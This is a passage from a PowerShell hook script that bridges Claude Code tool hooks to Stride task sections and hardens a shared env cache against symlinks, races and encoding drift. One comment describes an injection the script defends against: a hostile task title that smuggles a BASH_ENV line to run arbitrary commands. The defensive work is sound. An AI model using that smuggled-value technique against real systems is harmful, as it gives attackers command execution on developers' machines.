# stride-hook.ps1 — Bridges Claude Code hooks to Stride .stride.md hook execution
#
# PowerShell companion to stride-hook.sh for Windows compatibility.
# Called by Claude Code's PreToolUse/PostToolUse hooks (configured in hooks.json).
# Receives hook JSON on stdin, determines if the Bash command is a Stride API call,
# and if so, parses and executes the corresponding .stride.md section.
#
# Usage: echo '{"tool_input":{"command":"curl ..."}}' | pwsh stride-hook.ps1 <pre|post>
#
# Exit codes:
#   0 — Success (or not a Stride API call)
#   2 — Hook command failed (blocks the tool call in PreToolUse context)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

# --- Arguments and paths ---
$Phase = if ($args.Count -gt 0) { $args[0] } else { '' }
$ProjectDir = if ($env:CLAUDE_PROJECT_DIR) { $env:CLAUDE_PROJECT_DIR } else { '.' }
$StrideMd = Join-Path $ProjectDir '.stride.md'
$EnvCache = Join-Path $ProjectDir '.stride-env-cache'

# (D600) A project folder can hold files someone else made, so no write to the
# plugin's state may follow a link out of it.

# The attributes of what is at $Path itself, a link (a dangling one too) never
# followed; -1 when nothing is there.
function Get-StridePathAttribute {
    param([string]$Path)
    $full = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Path)
    return [int](New-Object System.IO.FileInfo($full)).Attributes
}

function Test-StrideLink {
    param([string]$Path)
    $a = Get-StridePathAttribute -Path $Path
    return ($a -ne -1 -and ($a -band [int][System.IO.FileAttributes]::ReparsePoint) -ne 0)
}

# Removes a link and leaves what it points at alone. Anything else stays.
function Remove-StrideLink {
    param([string]$Path)
    if (-not (Test-StrideLink -Path $Path)) { return }
    $full = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Path)
    try { [System.IO.File]::Delete($full) } catch { }
    # Windows removes a link to a directory only as a directory.
    if (Test-StrideLink -Path $Path) { try { [System.IO.Directory]::Delete($full, $false) } catch { } }
}

# Renames the finished temporary file $Tmp onto the state file $Dest. A link
# there is removed first: Move-Item would move INTO a linked directory. Throws
# when it cannot, so the caller's catch cleans up.
function Move-StrideStateFile {
    param([string]$Tmp, [string]$Dest)
    Remove-StrideLink -Path $Dest
    if ((Test-StrideLink -Path $Dest) -or (Test-Path -LiteralPath $Dest -PathType Container)) {
        throw 'the state path is not a file'
    }
    Move-Item -LiteralPath $Tmp -Destination $Dest -Force -ErrorAction Stop
}

# True while .stride may be used: a real directory, or absent. A link, or
# anything else of that name, is never used, and nothing is then recorded.
function Test-StrideDirOk {
    $a = Get-StridePathAttribute -Path (Join-Path $ProjectDir '.stride')
    if ($a -eq -1) { return $true }
    return (($a -band [int][System.IO.FileAttributes]::ReparsePoint) -eq 0 -and
        ($a -band [int][System.IO.FileAttributes]::Directory) -ne 0)
}

# The state directory. While .stride is not used this names a place below a
# file, where no path can exist: every read finds nothing, every write fails.
function Get-StrideDir {
    if (Test-StrideDirOk) { return (Join-Path $ProjectDir '.stride') }
    if ($env:OS -eq 'Windows_NT') { return (Join-Path $PSCommandPath '.stride') }
    return '/dev/null/.stride'
}

# Writes $Text to the state file $Dest through a temporary file and a rename, as
# UTF-8 with no byte-order mark. -Append adds to it only while it is a regular
# file; anything else is replaced, never written through. $false when it cannot.
function Write-StrideStateFile {
    param([string]$Dest, [string]$Text, [switch]$Append)
    $tmp = $null
    try {
        $dir = Get-StrideDir
        if (-not (Test-Path -LiteralPath $dir -PathType Container)) {
            New-Item -ItemType Directory -Force -Path $dir -ErrorAction Stop | Out-Null
        }
        # Absolute: .NET resolves a relative path against another directory.
        $full = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Dest)
        if ($Append -and (Test-Path -LiteralPath $full -PathType Leaf) -and -not (Test-StrideLink -Path $full)) {
            [System.IO.File]::AppendAllText($full, $Text)
            return $true
        }
        $tmp = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath(
            (Join-Path $dir ('state.' + [guid]::NewGuid().ToString('N'))))
        [System.IO.File]::WriteAllText($tmp, $Text)
        Move-StrideStateFile -Tmp $tmp -Dest $full
        return $true
    } catch {
        if ($tmp) { Remove-Item -LiteralPath $tmp -Force -ErrorAction SilentlyContinue }
        return $false
    }
}

# Creates the empty state file $Path, only where nothing exists: $false when
# something does. The link test is for Windows, where CreateNew follows a link to
# nothing and makes the file it points at.
function New-StrideStateFile {
    param([string]$Path)
    if (Test-StrideLink -Path $Path) { return $false }
    try {
        [IO.File]::Open($Path, [IO.FileMode]::CreateNew, [IO.FileAccess]::Write).Dispose()
        return $true
    } catch { return $false }
}

# The bash twin's stride_agent_links_clear: before every Bash command, removes the
# links in .stride, whatever their names, and those one folder down, since the
# skills' own commands write there with a plain > or tee. Real files stay.
# attachments is left alone: a download through a link there is refused below.
function Clear-StrideAgentLinks {
    param([string]$Dir, [int]$Depth = 2)
    foreach ($n in @([IO.Directory]::GetFileSystemEntries($Dir))) {
        if ($Depth -eq 2 -and [IO.Path]::GetFileName($n) -ceq 'attachments') { continue }
        if (Test-StrideLink -Path $n) { Remove-StrideLink -Path $n }
        elseif ($Depth -gt 1 -and [IO.Directory]::Exists($n)) { Clear-StrideAgentLinks -Dir $n -Depth ($Depth - 1) }
    }
}
if ($Phase -ceq 'pre' -and (Test-StrideDirOk) -and
    (Test-Path -LiteralPath (Join-Path $ProjectDir '.stride') -PathType Container)) {
    try { Clear-StrideAgentLinks -Dir (Get-StrideDir) } catch { }
}

# (D226) Whether THIS call's own response proved the task identity, and the id
# it proved. Mirrors stride-hook.sh's TASK_IDENTITY_REFRESHED / TASK_OWNER_ID.
# Declared here because Set-StrictMode makes reading an unset variable an
# error, and the gate is read on every before_doing route whether or not the
# claim block set it.
$script:TaskIdentityRefreshed = $false
# (W2522) The RAW text of the proven claim's `data` object, kept for the
# attachment download that runs after the before_doing section.
$script:AttachmentTaskText = $null
# (W2522) When this hook started, so the attachment deadline stays inside the
# host's 900 s PostToolUse timeout however long the before_doing section ran.
$script:HookStartUtc = [DateTime]::UtcNow
$script:TaskOwnerId = ''
# (W3188) The claim's claim_id once the claim's own payload proved it; empty
# otherwise, and then no TASK_CLAIM_ID is cached and no heartbeat is sent.
$script:TaskClaimId = ''
# (D228) Whether the most recent Invoke-StrideSection actually executed
# commands. A section with no commands returns 0 too, and callers that treat
# "exit 0" as "it ran and passed" get that wrong — see the after_goal marker.
$script:LastSectionRanCommands = $false

# (W2100) The snapshot base judgment, memoized once per process — mirror of the
# bash twin's SNAP_BASE_RESOLVED_DONE. Invoke-FinalizeAfterDoing runs twice per
# completion (once before the section's commands for the W1095 early upload,
# once after), and re-deriving the base the second time could pick up a
# different answer mid-run. The capture itself still re-runs per call, exactly
# as bash's does; it is only the JUDGMENT that is fixed.
# Declared here because Set-StrictMode makes reading an unset variable an error.
$script:SnapBaseResolvedDone = $false
$script:SnapBaseResolved = ''
$script:SnapBaseRefused = $false

# (W2100) Sentinel a range list carries when a task provably made no commits of
# its own. Mirrors stride-hook.sh's __stride_no_own_commits__ — Expand-OwnRanges
# must skip it rather than feed it to git as a revision.
$script:StrideNoOwnCommits = '__stride_no_own_commits__'

# (W2102/D255) Sentinel an owned-set record carries when the loop delta held
# more commits than the cap. Distinct from empty: empty means "the loop authored
# nothing", OVERFLOW means "too many to name", and the two take DIFFERENT paths
# in the classifier — empty falls back to the D244 purity heuristic, OVERFLOW
# does too, but for the opposite reason (a truncated list would mis-subtract).
$script:StrideOwnedOverflow = 'OVERFLOW'

# (W2102/D255) The after_doing loop delta, and the once-per-completion guards
# around recording it. Declared here because Set-StrictMode makes reading an
# unset variable an error.
$script:SnapOwnedH0 = ''
$script:SnapOwnedH1 = ''
$script:SnapOwnedLoopRan = $false
$script:SnapOwnedRecorded = $false
$script:SnapOwnedSet = ''
# (W2102) The attributed ranges, computed once with the base so the pre-loop and
# post-loop captures classify identically - the ordering bash uses.
$script:SnapOwnRanges = ''

# (W2103/D274) The open-window sweep threshold. Below this many open windows the
# sweep runs no git at all and proves nothing dead, so an ordinary cache pays
# nothing. This is NOT a cap: open windows are never evicted by count.
$script:StrideOpenWindowSweepAt = 20

# (D226) Atomic env-cache write, mirroring the bash twin's write_env_cache.
# Every truncating write goes through here so no reader can observe a partial
# cache. The temp is staged in .stride/ — already hard-excluded from capture
# and from project gitignores, unlike a sibling .stride-env-cache.XXXX — and
# on the same filesystem, so Move-Item is a rename. On any failure the
# PREVIOUS cache survives, and the failure is announced rather than swallowed.
#
# One host caveat, stated because it is easy to verify on the wrong one:
# stride-hook.sh execs `powershell.exe` (Windows PowerShell 5.1), not `pwsh`.
# .NET Framework has no File.Move(src, dst, overwrite), so 5.1 implements
# `-Force` as delete-then-move. "Never partial" still holds there — a reader
# sees the old cache or none — but "never absent" does not: a crash inside
# that window leaves no cache, which degrades safely to the HEAD~1 fallback.
# THE RECORD DEFINITION — which executor wins, per axis (D281)
#
# stride-hook.sh and stride-hook.ps1 share one .stride-env-cache in a mixed
# checkout, and it anchors snapshot bases and window attribution. They disagreed
# about what a record IS and what one SAYS. This is the ruling, made once, so the
# divergences are not patched separately and left to drift apart again.
#
#   LINE TERMINATORS — bash wins. A record ends at LF and only at LF; a lone CR
#   and a CRLF are data inside a line, never terminators. Already true since
#   W2101. D281 adds that the BYTES of such a value survive an unrelated write.
#
#   ENCODING SIGNATURE — bash wins. The cache is a byte stream with no declared
#   encoding. A BOM is three data bytes on the first line, not a marker: it is
#   preserved, never emitted, and never re-encoded. THE STORAGE PROJECTION above
#   is what makes that literal rather than aspirational; UTF-8 is the
#   interpretation applied only at the process-environment boundary.
#
#   MULTI-LINE VALUES — bash wins for the FILE FORMAT, the ps1 for ITS OWN
#   WRITES, and this asymmetry is deliberate and permanent. A quoted value may
#   legally span physical lines and `source` reassembles it, so both READERS
#   honour that. But the ps1's own writers flatten, because ConvertTo-FlatEnvValue
#   is one of the two halves that closed D280's BASH_ENV route, and its class is
#   wider than CR/LF (NEL, LS, PS) because .NET and PowerShell readers honour
#   terminators bash does not. This is a CONTENT divergence, not a PRESENCE one:
#   both readers present a TASK_TITLE either way, only the newlines differ.
#
# What this ruling does NOT cover, named so its absence is not read as coverage:
# the double-quote and '#' gap in Split-EnvCacheRecord and in bash's awk scanner,
# which both document as deliberate — closing it on one side alone would
# manufacture the very divergence this layer exists to prevent.
#
# WHERE EACH FILED DIVERGENCE IS NOW PINNED. The session that filed D281 listed
# four, and that session is not re-derivable, so the map lives here instead — it
# is the only way a later reader can audit the "present to one, present to the
# other" criterion from the code:
#
#   1 continuation line promoted to a record  -> closed by D280 r3; the loader
#     reads Split-EnvCacheRecord.Records, not physical lines. Pinned by the
#     23-series loader cases, notably 23j ("the whole record goes, interior
#     included - no promotion") and the BASH_ENV promotion block beside it.
#     NOT 22h4 — that is the CRLF/writer case below.
#   2 a CR destroyed by an unrelated write     -> 22h4 ("an unrelated write does
#     not promote a CRLF line" and "the CR survives the rewrite byte-faithfully").
#   4 bash EXECUTING a BOM-prefixed cache line -> reader half closed; 22h3 has
#     both executors call a BOM-prefixed record absent. The numbering follows
#     the task's own security_considerations, which name the BOM case as
#     divergence 4 — do not renumber it to close the gap below.
#
#   Divergence 3 is NOT recoverable from any surviving record. The session that
#   enumerated the four is gone, and neither the task text nor the in-source
#   comments name it. Left as a gap rather than guessed at, because a map whose
#   whole purpose is auditing criterion 4 is worse than useless if one row is
#   invented.
#
#   The invalid-byte class — destroyed by a rewrite — is what THIS change
#   closes. It is the residue the source called the D281 root cause rather than
#   one of the four numbered divergences. 22h5 and 22h6b pin the ps1 side;
#   22h6c pins it across both executors on one shared cache.
#
# The bash side is UNCHANGED by this ruling. Both axes that could have obliged it
# resolve to no-change, and each is recorded at its site in stride-hook.sh rather
# than left as an absence a later reader would have to guess about.

# (D282) The cache's raw bytes, or $null when it does not exist. This is the
# fingerprint the compare-and-swap below is taken against: comparing CONTENT
# rather than a timestamp, because the writers stage-and-rename within the same
# second routinely and a coarse mtime would miss it. The cache is small — the
# comparison is cheaper than the write it guards.
function Get-EnvCacheRawByte {
    try {
        $p = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($EnvCache)
        # ABSENT and NOT-A-FILE are different answers, and conflating them was a
        # regression this change introduced. -PathType Leaf is false for a
        # DIRECTORY, so a directory at the cache path reported absent; the swap
        # then matched "expected absent", Move-Item relocated the staged temp
        # INTO the directory, and Set-TaskRecord returned success over a cache
        # that does not exist as a file — stranding a copy carrying TASK_*
        # identity lines at an unintended path. The pre-D282 code failed SAFE
        # here (Test-Path with no -PathType is true for a container, the
        # splitter threw, and the write refused); this failed success-shaped,
        # which is the very shape D282 exists to close.
        if (-not (Test-Path -LiteralPath $p)) { return $null }
        if (-not (Test-Path -LiteralPath $p -PathType Leaf)) { return 'unreadable' }
        # The unary comma is load-bearing. PowerShell unrolls a returned array
        # into the pipeline, so a ZERO-BYTE cache would come back as $null —
        # indistinguishable from an absent one, and a swap taken against
        # "expected absent" would then commit over a 0-byte file another process
        # had just created. Write-EnvCache -Lines @() produces exactly that
        # state, so it is reachable rather than theoretical. Wrapping keeps the
        # empty byte[] an empty byte[].
        return ,([System.IO.File]::ReadAllBytes($p))
    } catch {
        # Unreadable is NOT the same as absent, and must not be reported as it:
        # returning $null here would let a swap succeed against "expected
        # absent" when the file is simply locked by another process.
        return 'unreadable'
    }
}

# (D282) Byte equality for the compare-and-swap. $null means "expected absent".
function Test-EnvCacheUnchanged {
    param($Expected, $Actual)
    if ($Expected -is [string] -or $Actual -is [string]) { return $false }  # 'unreadable' sentinel
    if ($null -eq $Expected -and $null -eq $Actual) { return $true }
    if ($null -eq $Expected -or $null -eq $Actual) { return $false }
    if ($Expected.Length -ne $Actual.Length) { return $false }
    for ($i = 0; $i -lt $Expected.Length; $i++) {
        if ($Expected[$i] -ne $Actual[$i]) { return $false }
    }
    return $true
}

function Write-EnvCache {
    param([string[]]$Lines, $ExpectBytes, [switch]$CompareAndSwap)
    $stageDir = Get-StrideDir
    $tmp = ''
    if (-not (Test-StrideDirOk)) {
        [Console]::Error.WriteLine('stride-hook: .stride is a link or not a folder, so it is not used and nothing is recorded')
    }
    try {
        if (-not (Test-Path $stageDir)) {
            New-Item -ItemType Directory -Path $stageDir -Force -ErrorAction Stop | Out-Null
        }
        $tmp = Join-Path $stageDir ("env-cache." + [System.IO.Path]::GetRandomFileName())
        # (W2101) TWO byte-level divergences on Windows PowerShell 5.1 — the
        # interpreter stride-hook.sh execs — both invisible to every pwsh-7 test
        # and both breaking the same cross-executor promise:
        #
        #   BOM — Set-Content -Encoding UTF8 is BOM-less under pwsh 7 but
        #     BOM-prefixed under 5.1, which makes the FIRST line's key
        #     unmatchable to bash's `^KEY=` and garbled when sourced.
        #   CRLF — WriteAllLines terminates with Environment.NewLine, which is
        #     CRLF under 5.1. bash's read_task_record shape check `^KEY='...'$`
        #     then fails on the trailing CR, and worse, a SOURCED value keeps it:
        #     TASK_BASE_REF becomes "<sha>`r" and is handed to git that way.
        #
        # So the terminator is written explicitly as LF rather than left to the
        # platform. Byte-identical to the previous behaviour under pwsh 7 on
        # POSIX, so nothing already asserted moves.
        # (D281) A character above U+00FF means this line never passed its IN
        # boundary: ISO-8859-1 would encode it as '?' (0x3F), silently corrupting
        # it. Refuse the whole write and keep the previous cache — the contract
        # this function already keeps on every other failure. Deliberately NOT
        # auto-repaired: 'every char <= U+00FF' cannot distinguish an already
        # converted byte-string from an unconverted 'café', so a repair would
        # corrupt the legitimate case. Only the KEY is named; the value may carry
        # task text.
        if ($Lines) {
            foreach ($_l in @($Lines)) {
                if ($null -eq $_l) { continue }
                foreach ($_c in $_l.ToCharArray()) {
                    if ([int]$_c -gt 0xFF) {
                        $_eq = $_l.IndexOf('=')
                        $_key = if ($_eq -gt 0) { $_l.Substring(0, $_eq) } else { '<unkeyed line>' }
                        [Console]::Error.WriteLine('stride-hook: refusing an env-cache write; a line was not projected to the cache byte-string: ' + (ConvertTo-PrintableForLog -Value $_key))
                        return $false
                    }
                }
            }
        }
        $joined = ''
        if ($Lines -and @($Lines).Count -gt 0) { $joined = (@($Lines) -join "`n") + "`n" }
        # Resolve to an ABSOLUTE path before handing it to the .NET API. The
        # provider cmdlets around this line (Test-Path, Move-Item, Remove-Item)
        # resolve against PowerShell's location, while [System.IO.File]::*
        # resolves against [Environment]::CurrentDirectory, which Set-Location
        # does NOT update — and Invoke-StrideSection does Set-Location $ProjectDir
        # before a before_doing capture reaches here. With a relative
        # CLAUDE_PROJECT_DIR the two would disagree: the temp lands outside the
        # intended tree, Move-Item cannot find it, and the cleanup misses it too,
        # stranding a file containing the whole env cache somewhere unintended.
        $tmpFull = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($tmp)
        # (D281) ISO-8859-1, matching Get-EnvCacheLine — see THE STORAGE PROJECTION.
        [System.IO.File]::WriteAllText($tmpFull, $joined, [System.Text.Encoding]::GetEncoding(28591))
        # (D282) COMPARE AND SWAP, immediately before the rename and after the
        # temp is fully staged, so the window between the check and the commit
        # is one Move-Item rather than a read, a filter and a file write.
        #
        # This narrows the race; it does not make the write atomic, and saying
        # so plainly matters more than the fix does. A writer landing between
        # this check and the Move-Item is still lost. What it removes is the
        # wide window W2102 opened, where Invoke-FinalizeAfterDoing holds a read
        # across Build-ChangedFilesSnapshot — a git shell-out — and then commits
        # against it.
        #
        # A lock was the alternative and was rejected for this task: FileShare
        # on the ps1 side cannot coordinate with a concurrent BASH writer in a
        # mixed checkout, which is the case that motivated the defect, and 5.1's
        # Move-Item -Force is a non-atomic delete-then-move, so a lock design
        # risks introducing an absent-cache window that does not exist today.
        if ($CompareAndSwap) {
            $nowBytes = Get-EnvCacheRawByte
            if (-not (Test-EnvCacheUnchanged -Expected $ExpectBytes -Actual $nowBytes)) {
                if ($tmp -and (Test-Path $tmp)) { Remove-Item -Force -LiteralPath $tmp -ErrorAction SilentlyContinue }
                return 'changed'
            }
        }
        Move-StrideStateFile -Tmp $tmp -Dest $EnvCache
        return $true
    } catch {
        if ($tmp -and (Test-Path $tmp)) {
            Remove-Item -Force -LiteralPath $tmp -ErrorAction SilentlyContinue
        }
        [Console]::Error.WriteLine('stride-hook: could not commit an env-cache write; keeping the previous cache')
        return $false
    }
}
# (D289) The compare-and-swap RETRY, generalized out of Set-TaskRecord.
#
# D282 gave Set-TaskRecord this loop and left the other five Write-EnvCache
# callers committing a whole-file replace against whatever they read whenever
# they happened to read it. That closed one direction of the race and left the
# reverse open: a claim-side or finalize-side rewrite could still discard a
# record write committed inside ITS window. The loop is the same either way,
# so it lives here once rather than being copied five more times - the drift
# cost of copied guards is the lesson D288 wrote down two defects ago.
#
# $Build is invoked once per attempt with the fingerprint of the cache as it
# was read for THAT attempt, and must return the complete replacement line set.
# Re-invoking it is what makes a retry a fix rather than a repeat: the second
# attempt re-reads and re-applies its filter against the CONCURRENT writer's
# content, not against our stale snapshot.
#
# THE $Build IS AN UNBOUND SCRIPTBLOCK, so its free variables resolve up the
# DYNAMIC chain - through THIS function's frame before reaching the caller's.
# A local added here can therefore silently capture a name a Build reads. It is
# correct as written: no Build reads any of $attempt, $before, $newArr, $built,
# $rc, $nowBytes, $What, $Build or $DeleteWhenEmpty as a free variable. The
# exposed names are the read-only free reads - $Key/$Value, $taskJson,
# $written/$cacheLines/$AlsoDropPattern, and $baseRef/$owner/$ownerKey - and NOT
# $kept/$records/$preserved, which every Build assigns before use and so
# shadows. Before adding a local here, check that list.
#
# A $Build REFUSES BY THROWING, never by returning nothing. That is not a style
# choice: PowerShell unrolls a returned array, so a Build returning @() arrives
# here as $null, indistinguishable from a Build that returned nothing on
# purpose - and one of the callers is the claim branch whose EMPTY result means
# "delete the cache". Reading that as a refusal would have made the delete
# unreachable. Throwing is also what the callers already did before D289, each
# with its own `throw 'env cache ends inside a quoted value'` landing in an
# enclosing catch, so the contract is the one they were written against.
#
# -DeleteWhenEmpty is for the one caller whose empty result means "remove the
# cache" rather than "write nothing": the claim block's unparseable-response
# branch. That delete is fingerprint-checked here rather than left bare, since
# an unguarded Remove-Item discards a concurrent write more completely than any
# rewrite does.
#
# One unguarded Remove-Item REMAINS, and saying so here keeps the sentence
# above from overclaiming: the after_review lifecycle cleanup removes the cache
# outright. It is deliberately left alone - it yields an ABSENT cache rather
# than an older task's identity, both cache-TASK_ID consumers no-op when
# TASK_ID is unset, and an in-flight claim carries its own swap - so it is not
# a reversion vector. Named rather than silently excepted.
function Invoke-EnvCacheRewrite {
    param(
        [scriptblock]$Build,
        [string]$What = 'the env cache',
        [switch]$DeleteWhenEmpty
    )
    # (D600) A link to a folder can never be read as a cache, so it would block
    # every write. Removed like any other link in a state file's place.
    if ((Test-Path -LiteralPath $EnvCache -PathType Container) -and (Test-StrideDirOk)) { Remove-StrideLink -Path $EnvCache }
    $attempt = 0
    while ($true) {
        $attempt++
        $before = Get-EnvCacheRawByte
        if ($before -is [string]) {
            # 'unreadable' - the file exists but could not be read. Refuse
            # rather than treat it as absent, for the reason Set-TaskRecord
            # states at length: both executors rewrite the WHOLE file, so
            # reading an unreadable cache as empty drops every other record.
            [Console]::Error.WriteLine("stride-hook: could not read the env cache to rewrite $What; leaving the cache untouched")
            return $false
        }
        $newArr = $null
        try {
            $built = & $Build $before
            # (D289) Explicit, not `@($built)` alone. A scriptblock that emits
            # nothing yields $null here, and @($null) is a ONE-element array
            # holding $null on some hosts - which would make -DeleteWhenEmpty
            # never fire and write a blank cache where the claim branch means to
            # remove the file. Nothing executes this script under
            # powershell.exe 5.1 (the shipping host, per pitfall 3), so the
            # semantic is not one to take on trust from a pwsh 7 green run.
            if ($null -eq $built) { $newArr = @() } else { $newArr = @($built) }
        } catch {
            # The Build's own guard said no. Refuse the write outright: no
            # further attempts, previous cache untouched.
            # (D289) Diagnosed, not silent. Set-TaskRecord's own catch warned
            # here before the loop moved, and a refusal nobody can see is the
            # shape these defects keep being about.
            [Console]::Error.WriteLine("stride-hook: could not build the env-cache rewrite for $What; leaving the cache untouched")
            return $false
        }
        if ($DeleteWhenEmpty -and $newArr.Count -eq 0) {
            $nowBytes = Get-EnvCacheRawByte
            if (-not (Test-EnvCacheUnchanged -Expected $before -Actual $nowBytes)) {
                if ($attempt -ge 3) {
                    [Console]::Error.WriteLine("stride-hook: the env cache changed under $What on every attempt; leaving the concurrent write in place")
                    return $false
                }
                continue
            }
            Remove-Item -Force -LiteralPath $EnvCache -ErrorAction SilentlyContinue
            return $true
        }
        $rc = Write-EnvCache -Lines $newArr -ExpectBytes $before -CompareAndSwap
        if ($rc -is [string] -and $rc -eq 'changed') {
            if ($attempt -ge 3) {
                # Refuse rather than clobber - three collisions is a writer we
                # cannot keep up with, and overwriting its work is the exact
                # loss this defect is about.
                [Console]::Error.WriteLine("stride-hook: the env cache changed under $What on every attempt; leaving the concurrent write in place")
                return $false
            }
            continue
        }
        return [bool]$rc
    }
}

# ============================================================================
# (W2101) The PER-TASK RECORD layer — the data half of the window/attribution
# subsystem. Five families: TASK_BASE_REF, TASK_HEAD_REF, TASK_OWNED,
# TASK_BASE_AT, TASK_NARROWED.
#
# Before this, only TASK_BASE_REF existed here, and only as an inline env read.
# The other four appeared solely as string filters in the env FENCE, so nothing
# on this side could read or write them and the later G413 children had nowhere
# to persist a verdict.
#
# (W2102) THIS LAYER NOW HAS PRODUCTION CALL SITES - four of them, inventoried by test 22r. It shipped in W2101 with none, which is what the rest of this header describes:
# deciding WHEN to write a record is the orchestration (attributed_commit_ranges,
# compute_owned_set, another_open_window_exists, replay_narrowing_decision),
# which is explicitly out of scope. Writing a record at a moment bash does not
# would make the two executors' caches diverge in CONTENT — strictly worse than
# the current absence, since the same cache is written by one executor and read
# by the other in a mixed checkout.
#
# TWO ASYMMETRIES ARE PORTED FAITHFULLY RATHER THAN TIDIED:
#  * TASK_BASE_REF and TASK_HEAD_REF are read from the ENVIRONMENT; the other
#    three go through Read-TaskRecord's file+shape check. Bash does exactly this
#    (task_base_ref_for / task_head_ref_for use indirect expansion). The env read
#    IS weaker — an exported variable can forge one, and absent and empty are
#    indistinguishable — but these two feed the orphan-base guard and the
#    snapshot-base resolution, so making this side stricter would have the two
#    executors disagree about whether a window is usable, in precisely the mixed
#    environment the pitfall is about. A known asymmetry for G413 to revisit on
#    both platforms at once, never on one.
#  * The delete filter on write is BROAD (`^KEY=`, any shape) while the read is
#    STRICT (`^KEY='...'$`). Bash is identical. That is what lets a write clean
#    up a malformed or forged line for its own key that a read would never have
#    honoured.
# ============================================================================

# Quote a value the way bash's sq_escape does, for a file bash SOURCES.
#
# Wrap in single quotes; render every embedded ' as the four characters '\''
# (close, escaped literal quote, reopen). Inside single quotes bash treats $,
# backtick and backslash as inert, so this is what makes a hostile value data
# rather than syntax — the whole of security consideration B.
#
# .Replace(), NOT -replace: -replace is regex and its REPLACEMENT string treats
# $ specially. "'\''" contains no $ so -replace would happen to work today, but
# a reader cannot see that at a glance and a later edit would not be safe.
function ConvertTo-ShSingleQuoted {
    param([string]$Value)
    return "'" + $Value.Replace("'", "'\''") + "'"
}

# Flatten every line terminator a reader of this cache might honour.
#
# (D280) THE ONE flattener, used by both server-fed write sites, so they cannot
# drift apart again. They already did: both used `-replace "`r?`n", ' '`, which
# requires an LF, so a LONE CARRIAGE RETURN passed straight through. Quoting
# made the value inert to bash — `source` is genuinely defended — but quoting is
# irrelevant to THIS port's own readers, and .NET's StreamReader.ReadLine (what
# Get-Content uses) treats a bare CR as a line terminator. One logical cache
# line therefore split into several records, and the bulk loader exported each
# one. Demonstrated end to end, not theorised: a title carrying
# `<CR>BASH_ENV=<attacker-controlled file><CR>` planted BASH_ENV, which
# non-interactive bash sources before running a section — arbitrary command
# execution from a single hostile API response. The next Write-EnvCache then
# re-joined the CR-split lines with LF, promoting the forgery to a real line.
#
# The class is deliberately wider than CR and LF. NEL, LINE SEPARATOR and
# PARAGRAPH SEPARATOR are line terminators to several .NET and PowerShell
# readers, and no legitimate value in this cache — ids, titles, SHAs, yes/no,
# epoch digits — has any business carrying one. Refusing the whole class costs
# nothing and removes the next variant of this bug rather than the one instance.
# (D281) THE STORAGE PROJECTION. This layer's [string] is a sequence of BYTES,
# not text. Get-EnvCacheLine decodes and Write-EnvCache encodes with ISO-8859-1
# (code page 28591), which is bijective over 0x00-0xFF, so a line read from disk
# and written back is byte-identical for ANY byte sequence — valid UTF-8,
# invalid UTF-8, NUL, BOM, lone CR. UTF-8 could not do that: its decoder's
# invalid-byte fallback is REPLACEMENT, so a byte that is not valid UTF-8 became
# U+FFFD on read and EF BF BD on write, destroying a record the writer was never
# asked to touch, while bash's byte-oriented `grep -v` left it alone.
#
# This is not an approximation of the bash semantics, it IS them: bash preserves
# bytes because grep, awk and printf operate on bytes, and Latin-1 makes a
# PowerShell string in this layer mean exactly what a bash line means. Every
# filter here keys off ASCII, and UTF-8 lead and continuation bytes are all
# >= 0x80, so no multibyte character can produce a byte in the ASCII set the
# regexes, -like tests, IndexOf calls and quote scanner use — which is why none
# of them needed changing.
#
# The cost is a boundary discipline, and it is the one thing this design can get
# wrong. A value that is TEXT must be projected before it becomes a cache line,
# and a value leaving the cache for the process environment must be projected
# back. A missed IN boundary on a value holding U+0080-U+00FF — 'café' is the
# case — silently writes one byte where bash writes two, and Write-EnvCache's
# guard cannot catch it because those characters are <= U+00FF.
#
# THE BOUNDARIES, enumerated so a reader can reconcile this comment against
# `grep ConvertTo-CacheByteString` and get the same answer — TWO sites project,
# and the rest are ASCII-constrained by construction:
#
#   IN, projecting (2):
#     - the claim identity block, folded into its $flat lambda so all six lines
#       get it. Server-supplied title and identifier routinely carry non-ASCII.
#     - Set-HookEnv, for the same reason: the values are server text.
#
#   IN, ASCII-only by construction, so no projection and none needed (2):
#     - Set-TaskRecord. Its callers pass only 'yes'/'no', a git SHA, a
#       space-joined SHA list or the OVERFLOW sentinel, and epoch digits.
#     - the finalize block: a rev-parse SHA, the literal '1', a digit-gated
#       owner id, and an epoch.
#     A future caller handing either of these free-form text MUST project it, or
#     it lands as Latin-1 bytes. That is the whole failure mode.
#
#   OUT, projecting (1):
#     - the bulk loader's SetEnvironmentVariable. Without it every non-ASCII
#       value reaches each section child as mojibake.
#
# The end-to-end tests assert the ON-DISK BYTES of a non-ASCII title rather than
# a round-trip, because a round-trip is symmetric and passes under any
# self-consistent-but-wrong encoding.
#
# The encoding is constructed inside each function rather than memoized in a
# $script: variable: hooks/test-stride-hook.ps1 extracts these functions by AST
# and dot-sources them individually, where a top-level assignment does not exist
# and Set-StrictMode makes reading it a terminating error.

# Text -> the byte-string this layer stores. Call at every IN boundary.
function ConvertTo-CacheByteString {
    param([string]$Value)
    if ($null -eq $Value -or $Value -eq '') { return '' }
    $utf8 = New-Object System.Text.UTF8Encoding($false)
    return [System.Text.Encoding]::GetEncoding(28591).GetString($utf8.GetBytes($Value))
}

# The stored byte-string -> text. Call at the OUT boundary only.
function ConvertFrom-CacheByteString {
    param([string]$Value)
    if ($null -eq $Value -or $Value -eq '') { return '' }
    $utf8 = New-Object System.Text.UTF8Encoding($false)
    return $utf8.GetString([System.Text.Encoding]::GetEncoding(28591).GetBytes($Value))
}

function ConvertTo-FlatEnvValue {
    param([string]$Value)
    return ($Value -replace '[\r\n\u0085\u2028\u2029]', ' ')
}

# The exact inverse of ConvertTo-ShSingleQuoted, for the bulk loader.
#
# (D280) bash gets unquoting FREE from `. "$ENV_CACHE"` — the shell strips the
# quoting as it parses. This port's loader is a line regex that sets the RHS
# verbatim, so once the writers quote, the loader MUST unquote or every consumer
# starts seeing a value wrapped in quotes. That is why the writer change and this
# one have to land together: either alone is a regression.
#
# NOT a .Trim("'"). Trimming is not the inverse of the escaper and gets three
# cases wrong: on 'a'\''b' it would strip only the outer pair and leave the
